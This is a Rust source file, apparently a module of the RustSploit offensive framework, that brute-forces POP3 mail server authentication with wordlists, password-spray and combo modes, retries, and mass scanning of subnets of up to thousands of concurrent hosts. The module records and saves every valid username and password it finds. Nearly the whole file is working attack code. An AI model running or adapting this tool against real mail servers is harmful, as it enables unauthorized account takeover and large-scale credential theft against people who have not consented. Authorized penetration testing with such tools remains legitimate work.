use anyhow::{Context, Result, anyhow};
use colored::*;
use native_tls::TlsConnector;
use std::net::IpAddr;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::{
    BruteforceConfig, LoginResult, SubnetScanConfig, backoff_delay, generate_combos_mode,
    is_subnet_target, load_credential_file, parse_combo_mode, run_bruteforce,
    run_subnet_bruteforce,
};
use crate::utils::{
    cfg_prompt_default, cfg_prompt_existing_file, cfg_prompt_int_range, cfg_prompt_output_file,
    cfg_prompt_yes_no, load_lines,
};

pub fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "POP3 Brute Force".to_string(),
        description: "Brute-force POP3 authentication with SSL/TLS support. Tests credentials against POP3 mail servers with combo mode, retry logic, and subnet/mass scanning.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(110),
    }
}

// ============================================================================
// Error Classification
// ============================================================================

#[derive(Debug, Clone, PartialEq)]
enum Pop3ErrorType {
    AuthenticationFailed,
    ConnectionRefused,
    ConnectionTimeout,
    TlsError,
    Unknown,
}

impl Pop3ErrorType {
    /// Classify a POP3 error from its message string for smarter retry decisions.
    fn classify_error(msg: &str) -> Self {
        let lower = msg.to_lowercase();
        if lower.contains("authentication")
            || lower.contains("login")
            || lower.contains("-err")
            || lower.contains("invalid credential")
            || lower.contains("bad password")
        {
            Self::AuthenticationFailed
        } else if lower.contains("refused")
            || lower.contains("reset")
            || lower.contains("broken pipe")
        {
            Self::ConnectionRefused
        } else if lower.contains("timeout")
            || lower.contains("timed out")
            || lower.contains("deadline")
        {
            Self::ConnectionTimeout
        } else if lower.contains("tls")
            || lower.contains("ssl")
            || lower.contains("certificate")
            || lower.contains("handshake")
        {
            Self::TlsError
        } else {
            Self::Unknown
        }
    }

    /// Whether this error type is worth retrying.
    fn is_retryable(&self) -> bool {
        matches!(
            self,
            Self::ConnectionRefused | Self::ConnectionTimeout | Self::Unknown
        )
    }

    fn description(&self) -> &'static str {
        match self {
            Self::AuthenticationFailed => "Authentication failed",
            Self::ConnectionRefused => "Connection refused/reset",
            Self::ConnectionTimeout => "Connection timed out",
            Self::TlsError => "TLS/SSL error",
            Self::Unknown => "Unknown error",
        }
    }
}

#[derive(Debug)]
struct Pop3Error {
    error_type: Pop3ErrorType,
    message: String,
}

impl std::fmt::Display for Pop3Error {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "[{}] {}", self.error_type.description(), self.message)
    }
}

impl std::error::Error for Pop3Error {}

impl Pop3Error {
    fn from_anyhow(err: anyhow::Error) -> Self {
        let msg = err.to_string();
        let error_type = Pop3ErrorType::classify_error(&msg);
        Self {
            error_type,
            message: msg,
        }
    }
}

pub async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("pop3_bruteforce requires a single-host target")?;
    crate::mprintln!(
        "\n{}",
        "=== POP3 Bruteforce Module (RustSploit) ===".bold().cyan()
    );
    crate::mprintln!();

    // --- Subnet Scan Mode ---
    if is_subnet_target(target) {
        crate::mprintln!("{}", format!("[*] Target: {} (Subnet Scan)", target).cyan());

        let use_ssl = cfg_prompt_yes_no("use_ssl", "Use SSL/TLS (POP3S)?", false).await?;
        let default_port = if use_ssl { 995 } else { 110 };
        let port =
            cfg_prompt_int_range("port", "Port", default_port as i64, 1, 65535).await? as u16;
        let usernames_file =
            cfg_prompt_existing_file("username_wordlist", "Username wordlist").await?;
        let passwords_file =
            cfg_prompt_existing_file("password_wordlist", "Password wordlist").await?;
        let users = load_lines(&usernames_file)?;
        let passes = load_lines(&passwords_file)?;
        if users.is_empty() {
            return Err(anyhow!("User list empty"));
        }
        if passes.is_empty() {
            return Err(anyhow!("Pass list empty"));
        }

        let concurrency = cfg_prompt_int_range("concurrency", "Max concurrent hosts", 50, 1, 10000)
            .await? as usize;
        let verbose = cfg_prompt_yes_no("verbose", "Verbose mode?", false).await?;
        let output_file = cfg_prompt_output_file(
            "output_file",
            "Output result file",
            "pop3_subnet_results.txt",
        )
        .await?;

        let connection_timeout: u64 = 5;

        let limiter = ctx.limiter.clone();
        let module_path = ctx.module_path.clone();
        let hits = run_subnet_bruteforce(
            target,
            port,
            users,
            passes,
            &SubnetScanConfig {
                concurrency,
                verbose,
                output_file,
                service_name: "pop3",
                jitter_ms: 50,
                source_module: "creds/generic/pop3_credcheck",
                skip_tcp_check: false,
                state_file: None,
            },
            move |ip: IpAddr, port: u16, user: String, pass: String| {
                let limiter = limiter.clone();
                let module_path = module_path.clone();
                async move {
                    let target_str = ip.to_string();
                    limiter.acquire(&module_path, &target_str).await;
                    let res = tokio::task::spawn_blocking(move || {
                        attempt_pop3_login(
                            &target_str,
                            port,
                            &user,
                            &pass,
                            use_ssl,
                            connection_timeout,
                        )
                    })
                    .await;
                    match res {
                        Ok(Ok(true)) => LoginResult::Success,
                        Ok(Ok(false)) => LoginResult::AuthFailed,
                        Ok(Err(e)) => {
                            let retryable = e.error_type.is_retryable();
                            if retryable {
                                tokio::time::sleep(backoff_delay(250, 1, 4)).await;
                            }
                            LoginResult::Error {
                                message: e.message,
                                retryable,
                            }
                        }
                        Err(e) => LoginResult::Error {
                            message: format!("Task panic: {}", e),
                            retryable: false,
                        },
                    }
                }
            },
        )
        .await?;
        let mut outcome = ModuleOutcome::ok();
        for (host, user, pass) in &hits {
            outcome.findings.push(Finding {
                target: host.clone(),
                kind: FindingKind::Credential,
                message: format!("Valid POP3 credentials found: {}:{}", user, pass),
                data: Some(serde_json::json!({
                    "username": user,
                    "password": pass,
                    "service": "pop3",
                    "port": port,
                })),
            });
        }
        return Ok(outcome);
    }

    // --- Single Target Mode ---
    let mut outcome = ModuleOutcome::ok();
    let use_ssl = cfg_prompt_yes_no("use_ssl", "Use SSL/TLS (POP3S)?", false).await?;
    let default_port = if use_ssl { 995 } else { 110 };

    let port = cfg_prompt_int_range("port", "Port", default_port as i64, 1, 65535).await? as u16;
    let username_wordlist =
        cfg_prompt_existing_file("username_wordlist", "Username wordlist file").await?;
    let password_wordlist =
        cfg_prompt_existing_file("password_wordlist", "Password wordlist file").await?;

    let threads = cfg_prompt_int_range("threads", "Threads", 16, 1, 256).await? as usize;
    let delay_ms = cfg_prompt_int_range("delay_ms", "Delay (ms)", 50, 0, 10000).await? as u64;
    let connection_timeout = cfg_prompt_int_range("timeout", "Timeout (s)", 5, 1, 60).await? as u64;

    let combo_input =
        cfg_prompt_default("combo_mode", "Combo mode (linear/combo/spray)", "combo").await?;
    let stop_on_success =
        cfg_prompt_yes_no("stop_on_success", "Stop on first valid login?", false).await?;

    let output_file =
        cfg_prompt_output_file("output_file", "Output file for results", "pop3_results.txt")
            .await?;

    let verbose = cfg_prompt_yes_no("verbose", "Verbose mode?", false).await?;
    let retry_on_error =
        cfg_prompt_yes_no("retry_on_error", "Retry failed connections?", true).await?;
    let max_retries = if retry_on_error {
        cfg_prompt_int_range("max_retries", "Max retries", 2, 1, 10).await? as usize
    } else {
        0
    };

    let usernames = load_lines(&username_wordlist)?;
    let passwords = load_lines(&password_wordlist)?;
    if usernames.is_empty() || passwords.is_empty() {
        anyhow::bail!("Username or password list is empty — nothing to bruteforce");
    }

    crate::mprintln!(
        "[*] Loaded {} usernames, {} passwords",
        usernames.len(),
        passwords.len()
    );

    let mut combos = generate_combos_mode(&usernames, &passwords, parse_combo_mode(&combo_input));
    if cfg_prompt_yes_no(
        "cred_file",
        "Load additional user:pass combos from file?",
        false,
    )
    .await?
    {
        let cred_path =
            cfg_prompt_existing_file("cred_file_path", "Credential file (user:pass per line)")
                .await?;
        combos.extend(load_credential_file(&cred_path)?);
    }

    crate::mprintln!();
    crate::mprintln!("{}", "[Starting Attack]".bold().yellow());
    crate::mprintln!();

    let limiter = ctx.limiter.clone();
    let module_path = ctx.module_path.clone();
    let try_login = move |t: String, p: u16, user: String, pass: String| {
        let limiter = limiter.clone();
        let module_path = module_path.clone();
        async move {
            limiter.acquire(&module_path, &t).await;
            let res = tokio::task::spawn_blocking(move || {
                attempt_pop3_login(&t, p, &user, &pass, use_ssl, connection_timeout)
            })
            .await;
            match res {
                Ok(Ok(true)) => LoginResult::Success,
                Ok(Ok(false)) => LoginResult::AuthFailed,
                Ok(Err(e)) => {
                    let retryable = e.error_type.is_retryable();
                    if retryable {
                        tokio::time::sleep(backoff_delay(250, 1, 4)).await;
                    }
                    LoginResult::Error {
                        message: e.message,
                        retryable,
                    }
                }
                Err(e) => LoginResult::Error {
                    message: format!("Task panic: {}", e),
                    retryable: false,
                },
            }
        }
    };

    let result = run_bruteforce(
        &BruteforceConfig {
            target: target.to_string(),
            port,
            concurrency: threads,
            stop_on_success,
            verbose,
            delay_ms,
            max_retries,
            service_name: "pop3",
            jitter_ms: 50,
            source_module: "creds/generic/pop3_credcheck",
        },
        combos,
        try_login,
    )
    .await?;

    result.print_found();
    result.save_to_file(&output_file)?;

    for (host, user, pass) in &result.found {
        outcome.findings.push(Finding {
            target: host.clone(),
            kind: FindingKind::Credential,
            message: format!("Valid POP3 credentials found: {}:{}", user, pass),
            data: Some(serde_json::json!({
                "username": user,
                "password": pass,
                "service": "pop3",
                "port": port,
            })),
        });
    }
    Ok(outcome)
}

/// POP3 responses are single-line status replies (`+OK ...` / `-ERR ...`),
/// but a single TCP `read` is not guaranteed to deliver the whole line and a
/// peer close (n == 0) must never be misreported as an auth failure. Read
/// until a complete line (LF-terminated) arrives, capped so a hostile server
/// cannot stream unbounded data, and classify an early close as a connection
/// error instead of a clean negative.
const MAX_POP3_LINE: usize = 4096;

fn read_pop3_line(stream: &mut impl std::io::Read) -> std::result::Result<String, Pop3Error> {
    let mut data: Vec<u8> = Vec::with_capacity(128);
    let mut chunk = [0u8; 512];
    loop {
        let n = stream
            .read(&mut chunk)
            .map_err(|e| Pop3Error::from_anyhow(e.into()))?;
        if n == 0 {
            if data.is_empty() {
                // Peer closed without sending a status line: a connection
                // failure, never an authentication rejection.
                return Err(Pop3Error {
                    error_type: Pop3ErrorType::ConnectionRefused,
                    message: "connection closed before POP3 status line".to_string(),
                });
            }
            // EOF after partial data — use what the server sent.
            break;
        }
        data.extend_from_slice(&chunk[..n]);
        if data.contains(&b'\n') {
            break;
        }
        if data.len() > MAX_POP3_LINE {
            return Err(Pop3Error {
                error_type: Pop3ErrorType::Unknown,
                message: format!("POP3 response exceeded {} bytes", MAX_POP3_LINE),
            });
        }
    }
    let text = String::from_utf8_lossy(&data);
    // Status line = up to the first CRLF/LF.
    match text.lines().next() {
        Some(line) => Ok(line.trim_end().to_string()),
        None => Err(Pop3Error {
            error_type: Pop3ErrorType::Unknown,
            message: "POP3 response contained no status line".to_string(),
        }),
    }
}

/// POP3 login result: Ok(true) = authenticated, Ok(false) = auth rejected, Err = classified error.
/// Shared POP3 authentication logic for both SSL and plain connections.
fn pop3_authenticate(
    stream: &mut (impl std::io::Read + std::io::Write),
    user: &str,
    pass: &str,
) -> std::result::Result<bool, Pop3Error> {
    // CRLF injection guard: USER/PASS are interpolated into protocol lines,
    // so a credential containing CR/LF would inject extra POP3 commands.
    if user.contains(['\r', '\n']) || pass.contains(['\r', '\n']) {
        return Err(Pop3Error {
            error_type: Pop3ErrorType::Unknown,
            message: "credential contains CR/LF — rejected (protocol injection guard)".to_string(),
        });
    }
    // Read the server greeting. A greeting that is not `+OK ...` (e.g. `-ERR`
    // or garbage) means the endpoint is not speaking POP3 correctly — that is
    // a connection/protocol problem, not a credential rejection.
    let greeting = read_pop3_line(stream)?;
    if !greeting.starts_with("+OK") {
        return Err(Pop3Error {
            error_type: Pop3ErrorType::Unknown,
            message: format!("unexpected POP3 server greeting: {}", greeting),
        });
    }

    // Send USER
    stream
        .write_all(format!("USER {}\r\n", user).as_bytes())
        .map_err(|e| Pop3Error::from_anyhow(e.into()))?;
    let user_reply = read_pop3_line(stream)?;
    if user_reply.starts_with("-ERR") {
        // Server definitively rejected the username.
        return Ok(false);
    }
    if !user_reply.starts_with("+OK") {
        return Err(Pop3Error {
            error_type: Pop3ErrorType::Unknown,
            message: format!("unexpected reply to USER: {}", user_reply),
        });
    }

    // Send PASS
    stream
        .write_all(format!("PASS {}\r\n", pass).as_bytes())
        .map_err(|e| Pop3Error::from_anyhow(e.into()))?;
    let pass_reply = read_pop3_line(stream)?;
    if pass_reply.starts_with("+OK") {
        if let Err(e) = stream.write_all(b"QUIT\r\n") {
            crate::meprintln!("[!] POP3 QUIT write error: {}", e);
        }
        if let Err(e) = stream.flush() {
            crate::meprintln!("[!] Flush error: {}", e);
        }
        return Ok(true);
    }
    if pass_reply.starts_with("-ERR") {
        // Server definitively rejected the credentials.
        return Ok(false);
    }

    Err(Pop3Error {
        error_type: Pop3ErrorType::Unknown,
        message: format!("unexpected reply to PASS: {}", pass_reply),
    })
}

fn attempt_pop3_login(
    target: &str,
    port: u16,
    user: &str,
    pass: &str,
    use_ssl: bool,
    timeout_secs: u64,
) -> std::result::Result<bool, Pop3Error> {
    let addr = crate::utils::network::format_host_port(target, port);
    let timeout = Duration::from_secs(timeout_secs);

    let socket_addr = std::net::ToSocketAddrs::to_socket_addrs(&addr)
        .map_err(|e| Pop3Error::from_anyhow(e.into()))?
        .next()
        .ok_or_else(|| Pop3Error {
            error_type: Pop3ErrorType::ConnectionRefused,
            message: "Resolution failed".to_string(),
        })?;
    let stream = crate::utils::blocking_tcp_connect(&socket_addr, timeout)
        .map_err(|e| Pop3Error::from_anyhow(e.into()))?;
    if let Err(e) = stream.set_nodelay(true) {
        crate::meprintln!("[!] Socket option error: {}", e);
    }
    stream
        .set_read_timeout(Some(timeout))
        .map_err(|e| Pop3Error::from_anyhow(e.into()))?;
    stream
        .set_write_timeout(Some(timeout))
        .map_err(|e| Pop3Error::from_anyhow(e.into()))?;

    if use_ssl {
        let connector = TlsConnector::new().map_err(|e| Pop3Error {
            error_type: Pop3ErrorType::TlsError,
            message: e.to_string(),
        })?;
        let mut tls_stream = connector.connect(target, stream).map_err(|e| Pop3Error {
            error_type: Pop3ErrorType::TlsError,
            message: e.to_string(),
        })?;
        pop3_authenticate(&mut tls_stream, user, pass)
    } else {
        let mut plain_stream = stream;
        pop3_authenticate(&mut plain_stream, user, pass)
    }
}

/// Pre-flight validation: wordlist/credential-file paths and port values
/// that are already resolved (globals / API custom_prompts) are checked once,
/// so a bad option fails the run here instead of once per host.
async fn pop3_bruteforce_pre_check(ctx: &crate::module::ModuleCtx) -> anyhow::Result<()> {
    crate::utils::precheck::validate_common(ctx).await
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/pop3_bruteforce",
    native,
    pre_check = pop3_bruteforce_pre_check
);
